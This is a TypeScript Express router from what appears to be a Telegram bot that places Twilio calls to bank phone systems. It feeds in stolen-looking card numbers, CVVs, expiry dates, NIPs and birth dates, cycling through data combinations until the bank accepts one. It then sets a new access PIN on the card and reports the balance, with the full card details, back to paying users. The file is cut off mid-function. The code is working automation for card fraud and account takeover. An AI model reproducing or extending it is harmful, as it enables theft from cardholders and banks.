import {
  Router,
  type IRouter,
  type Request,
  type Response,
  type NextFunction,
} from "express";
import twilio from "twilio";
import { and, eq, isNull, ne } from "drizzle-orm";
import { db, callLogsTable, type CallLog } from "@workspace/db";
import { publishTurn } from "./inspect";
import { config } from "../lib/config";
import { logger } from "../lib/logger";
import { listenThen } from "../twilio/twiml";
import {
  buildSaldoTwiml,
  initialSaldoState,
  saldoFailureMessage,
  type SaldoState,
} from "../twilio/saldo";
import {
  getIvrAccessCode,
} from "../services/config-store";
import { getUserDefaultClave, refundSaldoCreditOnce, deductUserCredits } from "../services/access";
import {
  buildClaveTwiml,
  initialClaveState,
  isTransferPhrase,
  CLAVE_COMBINATIONS,
  FIXED_CLAVE_CP,
  FIXED_CLAVE_NIP,
  FIXED_CLAVE_PHONE,
  MAX_CLAVE_CALL_ATTEMPTS,
  type ClaveInputs,
  type ClaveState,
  type ClaveFailReason,
} from "../twilio/clave";
import { cancelOwnedCall, initiateCall } from "../services/calls";
import { getTwilioFromNumbers } from "../services/config-store";
import { getTwilioClient } from "../twilio/client";
import {
  extractBalanceText,
  extractAmount,
  trimBalanceAudio,
  formatBalanceMessage,
} from "../services/balance";
import { transcribeAudio } from "../services/transcription";
import { decryptField, encryptField } from "../lib/crypto";
import { bot, startCallProgress, stopCallProgress, transitionCallProgress, retainCallProgress, sendMessageQueued, sendDataLookupPrompt, notifyMasaldoComboEnd, notifyMassCallEnd, markCardBlocked } from "../telegram/bot";

const router: IRouter = Router();

/** Costo de una consulta de saldo (para devolver el crédito si falla el auto-saldo). */
const SALDO_COST = 0.10;

/**
 * Columnas sensibles del flujo de clave que se borran apenas termina la llamada.
 * Ya no hacen falta entre callbacks una vez que la llamada finalizó (con o sin
 * éxito), así que no tiene sentido conservarlas ni siquiera cifradas.
 */
const WIPE_SENSITIVE = {
  // `extension` guarda la tarjeta cifrada en el flujo de clave: también se borra
  // (el enmascarado del historial sigue funcionando con `cardLast4`).
  extension: null,
  cardExpiry: null,
  cardCvv: null,
  cardNip: null,
  birthDate: null,
  age: null,
  postalCode: null,
  cardPhone: null,
  newClave: null,
} as const;

/** Snapshot cifrado que conserva únicamente lo necesario para el reporte admin. */
type ReportSnapshot = {
  card?: string;
  expiry?: string;
  cvv?: string;
  rfc?: string;
  age?: string;
  name?: string;
  clave?: string;
};

/**
 * Copia los datos del intento antes de limpiarlos. Todos los valores se
 * cifran individualmente; el estado JSON nunca contiene PAN/CVV en claro.
 * Un snapshot existente tiene prioridad para que los reintentos no lo pierdan.
 */
function withReportSnapshot(
  state: unknown,
  log: Pick<CallLog, "extension" | "cardExpiry" | "cardCvv" | "age" | "newClave">,
): Record<string, unknown> {
  const base = state && typeof state === "object" ? state as Record<string, unknown> : {};
  const current = base["reportSnapshot"];
  const existing = current && typeof current === "object"
    ? current as ReportSnapshot
    : {};
  const stateValue = (key: string): string | undefined => {
    const value = base[key];
    return typeof value === "string" && value ? value : undefined;
  };
  const snapshot: ReportSnapshot = {
    ...existing,
    card: existing.card ?? encryptField(decryptField(log.extension) || undefined) ?? undefined,
    expiry: existing.expiry ?? encryptField(decryptField(log.cardExpiry) || undefined) ?? undefined,
    cvv: existing.cvv ?? encryptField(decryptField(log.cardCvv) || undefined) ?? undefined,
    rfc: existing.rfc ?? stateValue("rfcForAdmin"),
    age: existing.age ?? stateValue("ageForAdmin") ?? encryptField(decryptField(log.age) || undefined) ?? undefined,
    name: existing.name ?? stateValue("cardholderNameForAdmin"),
    clave: existing.clave ?? encryptField(decryptField(log.newClave) || undefined) ?? undefined,
  };
  return { ...base, reportSnapshot: snapshot };
}


/** Etiqueta segura para mostrar la llamada sin exponer la tarjeta completa. */
function displayTarget(log: CallLog): string {
  return log.cardLast4
    ? `tarjeta terminada en ${log.cardLast4}`
    : `ext. ${log.extension ?? ""}`;
}

/**
 * Construye el prefijo de tarjeta para el mensaje de saldo.
 * Formato: "{card}/{MM}/{YY}/{cvv}" con los datos que estén disponibles.
 * Para llamadas de saldo puras (sin CVV/expiración) devuelve solo el número.
 */
function buildCardPrefix(log: CallLog): string {
  const card = decryptField(log.extension) ?? "";
  if (!card) return log.cardLast4 ? `****${log.cardLast4}` : "";

  const expiry = decryptField(log.cardExpiry);
  const cvv    = decryptField(log.cardCvv);

  // Normalizar vencimiento a MM/YY (aceptar MMYY, MM/YY, MMAAAA).
  let expiryStr = "";
  if (expiry) {
    const digits = expiry.replace(/\D/g, "");
    if (digits.length === 4) expiryStr = `${digits.slice(0, 2)}/${digits.slice(2)}`;
    else if (digits.length >= 6) expiryStr = `${digits.slice(0, 2)}/${digits.slice(2, 4)}`;
    else expiryStr = expiry;
  }

  const parts: string[] = [card];
  if (expiryStr) parts.push(expiryStr);
  if (cvv) parts.push(cvv);
  return parts.join("/");
}


/** Validación opcional de la firma de Twilio en los callbacks. */
function twilioSignatureGuard(
  req: Request,
  res: Response,
  next: NextFunction,
): void {
  if (!config.validateTwilioSignature) {
    next();
    return;
  }
  const signature = req.header("X-Twilio-Signature") ?? "";
  const url = `${config.publicBaseUrl}${req.originalUrl}`;
  const params =
    req.method === "POST" ? (req.body as Record<string, unknown>) : {};
  const valid = twilio.validateRequest(
    config.twilio.authToken,
    signature,
    url,
    params,
  );
  if (!valid) {
    logger.warn({ url }, "invalid twilio signature");
    res.status(403).send("invalid signature");
    return;
  }
  next();
}

router.use(twilioSignatureGuard);

/**
 * Twilio pide las instrucciones (TwiML) de cada paso de la llamada.
 *
 * La llamada es adaptativa: en cada paso se escucha (Gather de voz) a que la
 * contestadora termine de hablar y recién entonces se envían los tonos. El
 * primer request (GET, sin `step`) solo escucha el saludo; los siguientes
 * (POST desde el Gather) traen `step` y el `SpeechResult` de lo que dijo el IVR.
 */
/* ── espejo de audio para CallWatch: solo en el primer turno ── */
const STREAM_URL = "wss://callwatch-kcrn9n7x.manus.space/api/twilio/media";

const streamXml = (inspectionId: string): string =>
  `<Start><Stream url="${STREAM_URL}" track="both_tracks">` +
  `<Parameter name="inspectionId" value="${inspectionId}"/>` +
  `<Parameter name="source" value="replit-ivr"/>` +
  `</Stream></Start>`;

async function handleTwiml(req: Request, res: Response): Promise<void> {
  const token = String(req.query["t"] ?? "");
  if (!token) {
    res.status(404).type("text/xml").send("<Response><Reject/></Response>");
    return;
  }
  const rows = await db
    .select()
    .from(callLogsTable)
    .where(eq(callLogsTable.callToken, token))
    .limit(1);
  const log = rows[0];

  // El <Start><Stream> debe ser el primer verbo y solo va una vez por llamada:
  // el stream vive hasta colgar, así que repetirlo acumula concurrentes.
  const firstTurn = !log.questionState;
  const inspectionId = String((req.body as Record<string, unknown>)?.["CallSid"] ?? "");
  const rawSend = res.send.bind(res);
  res.send = ((body: string) => {
    if (
      firstTurn &&
      typeof body === "string" &&
      body.includes("<Response>") &&
      !body.includes("<Start>") &&
      !body.includes("<Reject")
    ) {
      body = body.replace("<Response>", `<Response>${streamXml(inspectionId)}`);
    }
    if (typeof body === "string") {
      try {
        publishTurn({
          callSid: inspectionId,
          direction: String((req.body as Record<string, unknown>)?.["Direction"] ?? ""),
          speech: String((req.body as Record<string, unknown>)?.["SpeechResult"] ?? ""),
          confidence: String((req.body as Record<string, unknown>)?.["Confidence"] ?? ""),
          phase: String((log.questionState as { phase?: string } | null)?.phase ?? "-"),
          clean: (log.questionState as { answeredClean?: boolean } | null)?.answeredClean !== false,
          xml: body.slice(0, 1200),
          at: new Date().toISOString(),
        });
      } catch {
        // El inspector nunca debe tumbar un turno.
      }
    }
    return rawSend(body);
  }) as typeof res.send;

  if (!log) {
    logger.warn("twiml requested with unknown token");
    res.status(404).type("text/xml").send("<Response><Reject/></Response>");
    return;
  }
  if (log.status === "canceled") {
    res.type("text/xml").send("<Response><Hangup/></Response>");
    return;
  }

  const body = (req.body ?? {}) as Record<string, unknown>;
  const callbackSid = typeof body["CallSid"] === "string" ? body["CallSid"] : "";
  if (callbackSid && log.callSid && callbackSid !== log.callSid) {
    logger.warn({ callSid: callbackSid }, "twiml callback sid does not match token owner");
    res.status(404).type("text/xml").send("<Response><Reject/></Response>");
    return;
  }
  if (TERMINAL_CALL_STATUSES.has(log.status)) {
    res.type("text/xml").send("<Response><Hangup/></Response>");
    return;
  }
  const currentQuestionState = log.questionState && typeof log.questionState === "object"
    ? log.questionState as Record<string, unknown>
    : {};
  if (currentQuestionState["resultDelivery"] === "sending") {
    res.type("text/xml").send("<Response><Hangup/></Response>");
    return;
  }
  const speechResult = String(body["SpeechResult"] ?? "");
  const actionBaseUrl = `${config.publicBaseUrl}/api/twilio/twiml?t=${encodeURIComponent(
    token,
  )}`;

  // Flujo de generación de clave: guiado por el estado guardado en la base (no
  // por el índice `step` de la URL como el flujo de saldo).
  if (log.callType === "clave") {
    // Los datos sensibles están cifrados en reposo: se descifran solo aquí, en
    // memoria, para construir los tonos de la llamada.
    //
    // NIP, teléfono y CP son fijos para toda la operación: la columna solo manda
    // si trae valor (un reintento o un registro viejo puede venir vacío y el IVR
    // rechazaría el dato en blanco). La edad se recalcula desde `birthDate`.
    const inputs: ClaveInputs = {
      card: decryptField(log.extension),
      expiry: decryptField(log.cardExpiry),
      cvv: decryptField(log.cardCvv),
      nip: decryptField(log.cardNip) || FIXED_CLAVE_NIP,
      birthDate: decryptField(log.birthDate),
      age: decryptField(log.age),
      postalCode: decryptField(log.postalCode) || FIXED_CLAVE_CP,
      phone: decryptField(log.cardPhone) || FIXED_CLAVE_PHONE,
    };
    const result = buildClaveTwiml({
      inputs,
      includeToken: log.includeToken,
      // decryptField devuelve "" para valores vacíos: hay que caer al default
      // con `||` y no con `??`.
      newClave: decryptField(log.newClave) || config.ivrNewClave,
      speechResult,
      actionBaseUrl,
      seed: token,
      // El indice viaja aparte del estado: sin esto el combo se queda en el 0.
      comboIndex: (log.questionState as ClaveState | null)?.comboIndex,
      state: (log.questionState as ClaveState | null) ?? null,
    });
    // Traza de diagnóstico (SIN datos sensibles): qué dijo el IVR y cómo quedó el
    // estado. Permite reconstruir en qué pregunta se atasca la llamada.
    logger.info(
      {
        id: log.id,
        speech: speechResult.slice(0, 200),
        card4: inputs.card.slice(-4),
        phase: result.state.phase,
        qcount: result.state.qcount,
        attempts: result.state.attempts,
        finished: result.finished,
      },
      "clave callback",
    );
    // Persistir el estado ANTES de responder para que el próximo callback lo lea.
    const updates: Record<string, unknown> = { questionState: result.state };
    // Si la clave se programó con éxito: borrar los datos sensibles de inmediato.
    // Si falló: diferir el borrado a handleStatus para que pueda leer los datos
    // y lanzar el próximo reintento automático antes de wiparlos.
    //
    // EXCEPCIÓN — flujo combinado (pendingSaldo=true): handleStatus necesita
    // copiar los campos cifrados al registro temporal de saldo antes de limpiar
    // este registro. Nunca se copian valores en claro al estado JSON.
    if (result.finished && result.justSucceeded) {
      updates.questionState = withReportSnapshot(result.state, log) as any;
      if ((result.state as ClaveState).pendingSaldo) {
        // La limpieza completa se realiza después de crear el registro de saldo.
      } else {
        Object.assign(updates, WIPE_SENSITIVE);
      }
    }
    if (result.justSucceeded) updates["status"] = "completed";
    const questionState = updates.questionState as Record<string, unknown>;
    const otherUpdates = Object.fromEntries(
      Object.entries(updates).filter(([key]) => key !== "questionState"),
    );
    if (!await claimCallbackState(log, questionState, otherUpdates)) {
      res.type("text/xml").send("<Response><Hangup/></Response>");
      return;
    }
    if (result.justSucceeded) {
      // En el flujo combinado (/saldo): NO detener la barra de progreso ahora.
      // handleStatus la mutará a "Fase 2/2" cuando arranque la llamada de saldo,
      // reutilizando el mismo mensaje de Telegram.
      if (!(result.state as ClaveState).pendingSaldo) {
        stopCallProgress(log.callSid ?? "");
        const claveConfirm = decryptField(log.newClave);
        await sendMessageQueued(
          log.chatId,
          `✅ *¡Clave programada!*\n\n` +
          `🔑 Tu nueva clave de acceso es: \`${claveConfirm}\`\n` +
          `💳 ${displayTarget(log)}`,
          { parse_mode: "Markdown" },
        );
      }
      // En el flujo combinado el usuario recibirá la grabación del saldo como
      // resultado final; la confirmación de clave se omite.
    }
    res.type("text/xml").send(result.xml);
    return;
  }

  // ── Flujo de saldo ──────────────────────────────────────────────────────────
  // Máquina de estados guiada por frases del IVR:
  //   menu → card → [token_r1 → token_r2 → token_end →] code → confirm1 → done
  // El estado persiste en questionState entre callbacks.
  // ────────────────────────────────────────────────────────────────────────────

  // La tarjeta se guarda CIFRADA en la base; descifrarla antes de marcarla.
  const cardExtension = decryptField(log.extension) ?? "";

  // Request inicial (GET): marcar "2" (menú de saldo) de inmediato y escuchar.
  // El colector de tonos del menú está armado desde que conecta la llamada.
  if (req.method === "GET") {
    const VoiceResponse = twilio.twiml.VoiceResponse;
    const vr = new VoiceResponse();
    vr.play({ digits: "2" });
    listenThen(vr, actionBaseUrl, 2.5);
    const initialState = log.questionState && typeof log.questionState === "object"
      ? log.questionState as Record<string, unknown>
      : {};
    await db
      .update(callLogsTable)
      .set({ questionState: { ...initialSaldoState(), ...initialState } as any })
      .where(and(eq(callLogsTable.id, log.id), ne(callLogsTable.status, "canceled")));
    res.type("text/xml").send(vr.toString());
    return;
  }

  // POST: callback con lo que dijo el IVR.
  const prevSaldoPhase = (log.questionState as SaldoState | null)?.phase;
  const [globalAccessCode, userClaveEnc] = await Promise.all([
    getIvrAccessCode().catch(() => null),
    log.telegramUserId ? getUserDefaultClave(log.telegramUserId).catch(() => null) : Promise.resolve(null),
  ]);
  const accessCode =
    (userClaveEnc ? (decryptField(userClaveEnc) ?? null) : null)
    ?? globalAccessCode
    ?? config.ivrAccessCode;
  const result = buildSaldoTwiml({
    inputs: { card: cardExtension, accessCode, seed: token },
    speech: speechResult,
    state: (log.questionState as SaldoState | null),
    actionBaseUrl,
  });

  logger.info(
    {
      id: log.id,
      speech: speechResult.slice(0, 200),
      phase: result.state.phase,
      retries: result.state.retries,
      finished: result.finished,
    },
    "saldo callback",
  );

  const resultState = result.state as SaldoState;
  const resultSucceeded = result.finished && hasSaldoResult(resultState);
  const resultFailed = result.finished && !resultSucceeded;
  if (resultFailed) {
    resultState.succeeded = false;
    resultState.balanceText = undefined;
    resultState.failReason ??= "no_balance";
  }
  const claimedState = {
    ...resultState,
    ...(result.finished ? { transportStatus: "completed" } : {}),
    ...(resultSucceeded ? { resultDelivery: "sending" } : {}),
  } as Record<string, unknown>;
  if (!await claimCallbackState(
    log,
    claimedState,
    resultFailed ? { status: "failed" } : {},
  )) {
    res.type("text/xml").send("<Response><Hangup/></Response>");
    return;
  }

  // Cuando el SM entra a la fase "balance" (viene de "confirm1"), arrancar una
  // grabación puntual vía la API REST de Twilio. Así solo se graba el anuncio
  // del saldo (máximo 15 s), no toda la llamada. La grabación llega luego al
  // webhook /api/twilio/recording igual que la grabación completa de otros flujos.
  if (result.state.phase === "balance" && prevSaldoPhase === "awaitCue" && log.callSid) {
    void getTwilioClient()
      .calls(log.callSid)
      .recordings.create({
        recordingStatusCallback: `${config.publicBaseUrl}/api/twilio/recording`,
        recordingStatusCallbackEvent: ["completed"] as any,
        recordingStatusCallbackMethod: "POST",
        maxLength: 15,
      } as any)
      .catch((err) => logger.warn({ err }, "no se pudo iniciar grabación de saldo"));
  }

  // Si el saldo fue capturado via speech recognition (fase "balance"), enviarlo
  // al usuario de inmediato sin esperar la grabación.
  if (resultSucceeded) {
    const richState = resultState as SaldoState & Record<string, unknown>;
    const richMetadata = richState && (
      typeof richState["rfcForAdmin"] === "string" ||
      typeof richState["ageForAdmin"] === "string" ||
      typeof richState["cardholderNameForAdmin"] === "string" ||
      richState["saldoResultFormat"] === "detailed"
    )
      ? {
          rfc: decryptField(richState["rfcForAdmin"] as string) ?? undefined,
          age: typeof richState["ageForAdmin"] === "string"
            ? decryptField(richState["ageForAdmin"] as string) ?? undefined
            : undefined,
          name: typeof richState["cardholderNameForAdmin"] === "string"
            ? decryptField(richState["cardholderNameForAdmin"] as string) ?? undefined
            : undefined,
          createdAt: log.createdAt,
        }
      : undefined;
    const msg = formatBalanceMessage(resultState.balanceText!, buildCardPrefix(log), richMetadata);
    stopCallProgress(log.callSid ?? "");
    void (async () => {
      try {
        const delivered = await sendMessageQueued(log.chatId, msg, undefined, true);
        const finalized = await finalizeSaldoResultDelivery(log.id, delivered);
        if (finalized) {
          notifyMassCallEnd(log.chatId, log.callSid ?? "", true);
          notifyMasaldoComboEnd(log.chatId, true, log.callSid ?? "");
          if (delivered) await sendDataLookupPrompt(log.chatId, log.id);
        }
      } catch (err) {
        logger.error({ err, callSid: log.callSid }, "saldo result delivery failed");
        await finalizeSaldoResultDelivery(log.id, false);
      }
    })().catch((err) => {
      logger.error({ err, callSid: log.callSid }, "saldo result finalization failed");
    });
  } else if (resultFailed) {
    // El SM terminó sin saldo (fallo): limpiar la barra de progreso y marcar
    // el status ahora. handleStatus recibirá "completed" de Twilio pero no
    // tiene información suficiente para distinguir éxito de fallo en saldo.
    stopCallProgress(log.callSid ?? "");
    notifyMasaldoComboEnd(log.chatId, false, log.callSid ?? "");
    notifyMassCallEnd(log.chatId, log.callSid ?? "", false, resultState.failReason);
    void sendMessageQueued(log.chatId, saldoFailureMessage(result.state))
      .catch((err) => logger.error({ err }, "saldo fail message send error"));
  }

  res.type("text/xml").send(result.xml);
}

// GET para el request inicial de Twilio; POST para los callbacks del Gather.
router.post("/twilio/transcription", (req: Request, res: Response) => {
  const body = (req.body ?? {}) as Record<string, string>;
  logger.info(
    {
      callSid: body.CallSid,
      status: body.TranscriptionStatus,
      text: body.TranscriptionText,
    },
    "transcripcion de saldo",
  );
  res.status(204).end();
});

router.get("/twilio/twiml", handleTwiml);
router.post("/twilio/twiml", handleTwiml);

/** Callback de estado de la llamada (para notificar fallos). */
router.post("/twilio/status", (req: Request, res: Response) => {
  res.sendStatus(204);
  const body = req.body as Record<string, string>;
  void handleStatus(body).catch((err) =>
    logger.error({ err }, "failed to handle status callback"),
  );
});

/** Callback cuando la grabación está lista. */
router.post("/twilio/recording", (req: Request, res: Response) => {
  res.type("text/xml").send("<Response/>");
  const body = req.body as Record<string, string>;
  void handleRecording(body).catch((err) =>
    logger.error({ err }, "failed to handle recording callback"),
  );
});

const FAILED_STATUSES = new Set([
  "busy",
  "no-answer",
  "failed",
  "canceled",
]);

/** Solo confiamos en URLs de grabación servidas por Twilio. */
function isTwilioUrl(url: string): boolean {
  try {
    const { hostname } = new URL(url);
    return hostname === "api.twilio.com" || hostname.endsWith(".twilio.com");
  } catch {
    return false;
  }
}

async function findLog(callSid: string): Promise<CallLog | undefined> {
  const rows = await db
    .select()
    .from(callLogsTable)
    .where(eq(callLogsTable.callSid, callSid))
    .limit(1);
  return rows[0];
}

async function isLogCanceled(logId: number): Promise<boolean> {
  const rows = await db
    .select()
    .from(callLogsTable)
    .where(eq(callLogsTable.id, logId))
    .limit(1);
  return rows[0]?.status === "canceled";
}

function stateWhere(log: CallLog) {
  return log.questionState === null
    ? isNull(callLogsTable.questionState)
    : eq(callLogsTable.questionState, log.questionState);
}

/**
 * Compare-and-set persisted callback state. JSONB equality makes this atomic
 * across API workers, unlike a process-local lock.
 */
async function claimCallbackState(
  log: CallLog,
  questionState: Record<string, unknown>,
  updates: Record<string, unknown> = {},
): Promise<boolean> {
  const predicates = [
    eq(callLogsTable.id, log.id),
    stateWhere(log),
    ne(callLogsTable.status, "canceled"),
  ];
  if (typeof log.status === "string") predicates.push(eq(callLogsTable.status, log.status));
  const rows = await db
    .update(callLogsTable)
    .set({ ...updates, questionState: questionState as any })
    .where(and(...predicates))
    .returning({ id: callLogsTable.id });
  return rows.length > 0;
}

async function finalizeSaldoResultDelivery(
  logId: number,
  delivered: boolean,
): Promise<boolean> {
  // A recording callback may update its delivery marker while Telegram is
  // processing the text result. Re-read and compare-and-set the latest state
  // so one delivery cannot erase the other's state or a concurrent cancel.
  for (let attempt = 0; attempt < 3; attempt++) {
    const rows = await db
      .select()
      .from(callLogsTable)
      .where(eq(callLogsTable.id, logId))
      .limit(1);
    const current = rows[0];
    if (!current || current.status !== "initiated") return false;
    const state = current.questionState && typeof current.questionState === "object"
      ? current.questionState as Record<string, unknown>
      : {};
    if (state["resultDelivery"] !== "sending") return false;
    const finalizedState = {
      ...state,
      resultDelivery: delivered ? "delivered" : "failed",
    };
    const updated = await db
      .update(callLogsTable)
      .set({
        status: delivered ? "completed" : "error",
        questionState: finalizedState as any,
        ...(delivered ? {} : { errorMessage: "Telegram result delivery failed" }),
      })
      .where(and(
        eq(callLogsTable.id, logId),
        eq(callLogsTable.status, "initiated"),
        stateWhere(current),
      ))
      .returning({ id: callLogsTable.id });
    if (updated.length) return true;
  }
  return false;
}

const TERMINAL_CALL_STATUSES = new Set([
  "completed", "failed", "error", "busy", "no-answer", "canceled",
]);

function hasSaldoResult(state: Partial<SaldoState> | null | undefined): boolean {
  return state?.succeeded === true &&
    typeof state.balanceText === "string" &&
    state.balanceText.trim().length > 0 &&
    extractAmount(state.balanceText) !== null;
}

function normalizeClaveFailureState(
  state: ClaveState | null,
  fallback: NonNullable<ClaveState["failReason"]>,
): ClaveState {
  return {
    ...(state ?? initialClaveState()),
    phase: "done",
    succeeded: false,
    failReason: state?.failReason ?? fallback,
  };
}

async function handleStatus(body: Record<string, string>): Promise<void> {
  const callSid = body["CallSid"];
  const callStatus = body["CallStatus"];
  if (!callSid) return;
  const log = await findLog(callSid);
  if (!log) return;
  if (log.status === "canceled") {
    stopCallProgress(callSid);
    return;
  }

  if (callStatus && FAILED_STATUSES.has(callStatus)) {
    const state = log.questionState as Record<string, unknown> | null;
    if (
      hasSaldoResult(log.questionState as SaldoState | null) ||
      (log.callType === "clave" && state?.["succeeded"] === true)
    ) return;
    if (TERMINAL_CALL_STATUSES.has(log.status)) return;
    // Si era una llamada de clave, borrar los datos sensibles al terminar.
    const claveState = log.callType === "clave"
      ? (log.questionState as ClaveState | null)
      : null;
    const normalizedClaveState = log.callType === "clave"
      ? normalizeClaveFailureState(claveState, "twilio_call_failed")
      : null;
    const failedState = log.callType === "clave"
      ? withReportSnapshot(normalizedClaveState, log)
      : null;
    const nextState = log.callType === "clave"
      ? { ...(failedState ?? {}), transportStatus: callStatus, statusCallbackClaimed: true }
      : {
          ...((log.questionState && typeof log.questionState === "object")
            ? log.questionState as Record<string, unknown>
            : {}),
          transportStatus: callStatus,
          statusCallbackClaimed: true,
        };
    if (!await claimCallbackState(log, nextState, {
      status: callStatus,
      ...(log.callType === "clave" ? WIPE_SENSITIVE : {}),
    })) return;
    stopCallProgress(callSid);
    // Flujo combinado: la llamada ni siquiera conectó → devolver crédito de saldo.
    if (claveState?.pendingSaldo) {
      await refundSaldoCreditOnce(log.id, log.telegramUserId, SALDO_COST).catch((e) =>
        logger.warn({ e }, "no se pudo devolver crédito de saldo"),
      );
    }
    notifyMasaldoComboEnd(log.chatId, false, callSid);
    notifyMassCallEnd(log.chatId, callSid, false);
    await sendMessageQueued(
      log.chatId,
      log.callType === "saldo"
        ? "❌ La llamada no se completó (ocupado / sin respuesta)"
        : "❌ No se logró",
    );
    return;
  }

  if (callStatus === "completed" && log.callType !== "clave") {
    if (hasSaldoResult(log.questionState as SaldoState | null)) return;
    if (TERMINAL_CALL_STATUSES.has(log.status)) return;
    const state = (log.questionState && typeof log.questionState === "object")
      ? log.questionState as Record<string, unknown>
      : {};
    const noResultState = {
      ...state,
      succeeded: false,
      failReason: "no_balance",
      transportStatus: "completed",
      statusCallbackClaimed: true,
    };
    if (!await claimCallbackState(log, noResultState, { status: "failed" })) return;
    stopCallProgress(callSid);
    notifyMasaldoComboEnd(log.chatId, false, callSid);
    notifyMassCallEnd(log.chatId, callSid, false, "no_balance");
    await sendMessageQueued(log.chatId, "❌ No se logró consultar el saldo");
    return;
  }

  // La llamada de clave terminó sin haber programado la clave (nunca se llegó a
  // la frase de éxito): intentar con la siguiente combinación o avisar el fallo.
  // El éxito ya se notifica en handleTwiml.
  if (callStatus === "completed" && log.callType === "clave") {
    const state = log.questionState as ClaveState | null;
    const claimedState = {
      ...((state ?? {}) as Record<string, unknown>),
      statusCallbackClaimed: true,
      transportStatus: "completed",
    };
    if ((state as Record<string, unknown> | null)?.["statusCallbackClaimed"] === true) return;
    if (!await claimCallbackState(log, claimedState)) return;

    /**
     * Notifica el fallo de clave al usuario y, si era el flujo combinado
     * (/saldo), reembolsa el crédito de saldo que nunca se usó.
     */
    // Cada salida del flujo avisa distinto; sin esto todo cae en el generico.
    const TEXTO_FALLO: Partial<Record<ClaveFailReason, string>> = {
      servicio_caido: "🏦 El servicio del banco no esta disponible ahora mismo.",
      derivado_ejecutivo: "🎧 El IVR derivo a un ejecutivo: se cortan los combos.",
      tarjeta_sin_saldo: "🚫 La tarjeta no permite consultar el saldo.",
      info_incorrecta: "🔁 Datos rechazados: se pasa al combo siguiente.",
    };

    const failClave = async (message: string): Promise<void> => {
      stopCallProgress(callSid);
      if (state?.pendingSaldo) {
        await refundSaldoCreditOnce(log.id, log.telegramUserId, SALDO_COST).catch((e) =>
          logger.warn({ e }, "no se pudo devolver crédito de saldo"),
        );
      }
      notifyMasaldoComboEnd(log.chatId, false, callSid);
      await sendMessageQueued(log.chatId, message);
    };

    if (!state?.succeeded) {
      // Inferencia retroactiva de card_blocked: a veces el webhook de estado de
      // Twilio llega antes que el último callback de voz, por lo que la frase de
      // transferencia nunca pasa por buildClaveTwiml y failReason queda null.
      // Si lastSpeech tiene frase de transferencia y no se intentó ningún dato
      // personal (solo la tarjeta), deducir card_blocked para no gastar más combos.
      if (!state?.failReason && state?.phase === "done" && state?.lastSpeech) {
        const personalAttempted = (["fechaNac", "edad", "cp", "nip", "telefono"] as const)
          .some(k => (state.attempts?.[k] ?? 0) > 0);
        if (isTransferPhrase(state.lastSpeech)) {
          if (!personalAttempted) {
            // Sin datos personales → tarjeta completamente bloqueada.
            state.failReason = "card_blocked";
          } else {
            // Con datos personales → bloqueo de clave específico.
            state.failReason = "clave_block";
          }
        }
      }

      // El estado y el borrado sensible deben quedar juntos, incluso si el
      // webhook de estado ganó la carrera frente al último callback de voz.
      const normalizedState = normalizeClaveFailureState(
        state,
        state?.failReason ?? (state?.phase === "done" ? "combos_exhausted" : "ivr_hangup"),
      );
      const failedState = withReportSnapshot(normalizedState, log);
      await db
        .update(callLogsTable)
        .set({ status: "failed", questionState: failedState as any, ...WIPE_SENSITIVE })
        .where(and(eq(callLogsTable.id, log.id), ne(callLogsTable.status, "canceled")));
      if (await isLogCanceled(log.id)) return;

    // El número de tarjeta fue rechazado dos veces seguidas: el combo está mal.
    // Se reintenta con el siguiente combo; el aviso sale al agotarlos.
    if (state?.failReason === "card_invalid") {
      // Silencioso a propósito: no se avisa por Telegram aquí.
      // Sin return: cae al reintento con el siguiente combo.
    }

      // No reintentar si el banco reportó servicio no disponible.
      if (state?.failReason === "service_unavailable") {
        await failClave("😯Parece que el sistema del banco no está disponible en este momento");
        return;
      }

      // No reintentar si la tarjeta no puede procesarse en el IVR automático.
      if (state?.failReason === "card_blocked") {
        if (log.cardLast4) markCardBlocked(log.cardLast4);
        await failClave(
        `🚫 Tarjeta ****${log.cardLast4 ?? "????"}: el banco rechazó el número de cuenta.\n` +
          `Revisa los datos de la tarjeta y vuelve a intentarlo.`,
        );
        return;
      }

      // El IVR transfirió a ejecutivo DESPUÉS de recibir datos personales (NIP, etc.):
      // la tarjeta tiene un bloqueo de clave específico. No reintentar con otro combo
      // (seguiría fallando en el mismo punto), solo informar al usuario.
      if (state?.failReason === "clave_block") {
        await failClave("🥺Lo siento mucho parece que tú tarjeta tiene bloqueo de clave intenta con otra 🙏");
        return;
      }

      // La clave ya estaba asignada previamente: no reintentar con otro combo.
      // La clave que tenemos configurada YA FUNCIONA — ir directo al saldo y
      // avisar al usuario.
      if (state?.failReason === "clave_already_set") {
        // Leer todos los datos sensibles ANTES de que WIPE_SENSITIVE los borre de la DB.
        // El objeto log en memoria sigue teniendo los valores originales.
        const card        = decryptField(log.extension)  ?? "";
        const savedExpiry = decryptField(log.cardExpiry) ?? undefined;
        const savedCvv    = decryptField(log.cardCvv)    ?? undefined;
        const fromNumbers = await getTwilioFromNumbers();
        const fromNumber = fromNumbers.length > 0 ? fromNumbers[0] : config.twilio.phoneNumber;

        // En el flujo combinado (pendingSaldo) NO detenemos la barra todavía:
        // la transicionamos a la fase de saldo después de lanzar la llamada.
        if (!state.pendingSaldo) {
          stopCallProgress(callSid);
        }

        const alreadySetState = withReportSnapshot(state, log);
        await db
          .update(callLogsTable)
        .set({ status: "failed", questionState: alreadySetState as any, ...WIPE_SENSITIVE })
          .where(eq(callLogsTable.id, log.id));

        await sendMessageQueued(
          log.chatId,
          `😬parece ser que ya tenía esta clave tu tarjeta y checaré directo el saldo espera un minutitos más ..`,
        );

        // En el flujo combinado el crédito de saldo ya fue cobrado; en el flujo
        // normal (/clave) hay que deducirlo antes de lanzar la llamada.
        let saldoPaid = state.pendingSaldo ?? false;
        if (!saldoPaid) {
          saldoPaid = await deductUserCredits(log.telegramUserId, SALDO_COST).catch(() => false);
        }

        if (saldoPaid) {
          if (await isLogCanceled(log.id)) return;
          try {
            const saldoSid = await initiateCall({
              telegramUserId: log.telegramUserId,
              chatId:         log.chatId,
              extension:      card,
              cardExpiry:     savedExpiry,
              cardCvv:        savedCvv,
              includeToken:   log.includeToken ?? false,
              callType:       "saldo",
              fromNumber,
            });
            if (await isLogCanceled(log.id)) {
              await cancelOwnedCall(saldoSid, log.telegramUserId).catch((cancelErr) =>
                logger.warn({ cancelErr, saldoSid }, "could not cancel child saldo after parent cancellation"),
              );
              return;
            }
            if (state.pendingSaldo) {
              // Si la barra de la fase 1 ya no existe, se crea una nueva en fase 2
              // para que el usuario vea la transición aunque el handle se haya perdido.
              if (!transitionCallProgress(callSid, saldoSid)) {
